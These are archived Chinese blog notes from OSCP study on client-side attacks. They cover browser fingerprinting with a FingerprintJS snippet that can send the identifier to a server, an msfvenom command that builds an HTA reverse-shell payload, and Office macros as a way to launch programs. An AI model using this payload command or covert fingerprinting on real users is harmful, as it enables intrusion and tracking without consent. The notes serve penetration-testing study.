---
title: OSCP学习笔记（6）——客户端攻击
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2023/04/oscp%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%EF%BC%886%EF%BC%89-%E5%AE%A2%E6%88%B7%E7%AB%AF%E6%94%BB%E5%87%BB
published_at: '2023-04-13'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- OSCP
- 渗透
- 未分类
summary: 客户端攻击即攻击客户端软件、邮件 例如：浏览器、PDF、OFFICE、邮件附件、恶意链接 Fingerprin…
license: 版权归原作者所有
content_hash: sha256:d0ec457a8f2c23585ea4b9ca4bc03304128b69b049fc0a7054ddcf767706a673
---

> **原文标题**：OSCP学习笔记（6）——客户端攻击
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2023/04/oscp%E5%AD%A6%E4%B9%A0%E7%AC%94%E8%AE%B0%EF%BC%886%EF%BC%89-%E5%AE%A2%E6%88%B7%E7%AB%AF%E6%94%BB%E5%87%BB>
> **发布日期**：2023-04-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

客户端攻击即攻击客户端软件、邮件
例如：浏览器、PDF、OFFICE、邮件附件、恶意链接

### Fingerprintjs

Fingerprintjs是一个浏览器指纹库，它可以查询浏览器的属性，并从中计算出一个哈希的访问者标识符。与Cookie和本地存储不同，指纹在隐私模式下和浏览器数据被清除时仍然保持不变。
[Github-Fingerprintjs](https://github.com/fingerprintjs/fingerprintjs)

```javascript
<script>
  // Initialize the agent at application startup.
  const fpPromise = import('https://openfpcdn.io/fingerprintjs/v3')
    .then(FingerprintJS => FingerprintJS.load())
  // Get the visitor identifier when you need it.
  fpPromise
    .then(fp => fp.get())
    .then(result => {
      // This is the visitor identifier:
      const visitorId = result.visitorId
      console.log(visitorId)
    })
</script>
```

可以结合一些操作，把信息通过post等方法提交至指定服务端

### HTA程序

HTA文件可以被IE作为HTML应用程序执行。兼容ActiveX，支持JavaScript、VBScript，执行任意程序
仅针对IE、Edge有效
可以如下通过msf生成该反弹shell目标载荷

```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<HOST> LPORT=<PORT> -f hta-psh -o <FILENAME>.hta
```

### Office宏/嵌入对象

文档后缀为.doc或.docm
利用宏执行VBA代码，支持ActiveX、Windows脚本主机
也可以通过嵌入批处理文件/动态数据交换等功能启动任意程序
